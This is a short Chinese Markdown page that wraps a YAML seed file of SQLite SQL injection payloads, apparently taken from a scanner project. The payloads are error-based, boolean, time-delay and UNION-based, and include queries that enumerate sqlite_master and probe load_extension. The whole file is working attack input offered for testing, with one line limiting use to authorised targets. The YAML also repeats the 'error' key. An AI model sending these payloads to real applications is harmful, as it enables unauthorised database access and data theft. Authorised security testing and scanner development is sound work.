# SQLite SQL 注入载荷

按 DBMS 标记的 SQLite 报错与布尔载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# SQLite-specific SQLi payloads
seeds:
  sqli:
    error:
      - raw: "' AND 1=1 AND load_extension()-- "
        dbms: "SQLite"
        ctx: ["string"]
    boolean_true:
      - raw: "' AND 1=1 AND typeof(1)='integer'-- "
        dbms: "SQLite"
        ctx: ["string"]
      - raw: "1 AND typeof(1)='integer'-- "
        dbms: "SQLite"
        ctx: ["numeric"]
    boolean_false:
      - raw: "' AND 1=2 AND typeof(1)='integer'-- "
        dbms: "SQLite"
        ctx: ["string"]
      - raw: "1 AND typeof(1)='text'-- "
        dbms: "SQLite"
        ctx: ["numeric"]
    error:
      - raw: "' AND 1=1 AND load_extension('')-- "
        dbms: "SQLite"
        ctx: ["string"]
    time_sqlite:
      - raw: "' AND 1=1 AND randomblob(1000000000)-- "
        dbms: "SQLite"
      - raw: "' AND 1=1 AND (SELECT count(*) FROM pragma_table_info('x'))-- "
        dbms: "SQLite"
    union:
      - raw: "' UNION SELECT sqlite_version(),2-- "
        dbms: "SQLite"
        ctx: ["string"]
      - raw: "' UNION SELECT name,2 FROM sqlite_master-- "
        dbms: "SQLite"
        ctx: ["string"]
```

整理自 aimy-skill 的 `payload_seeds/sqlite.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
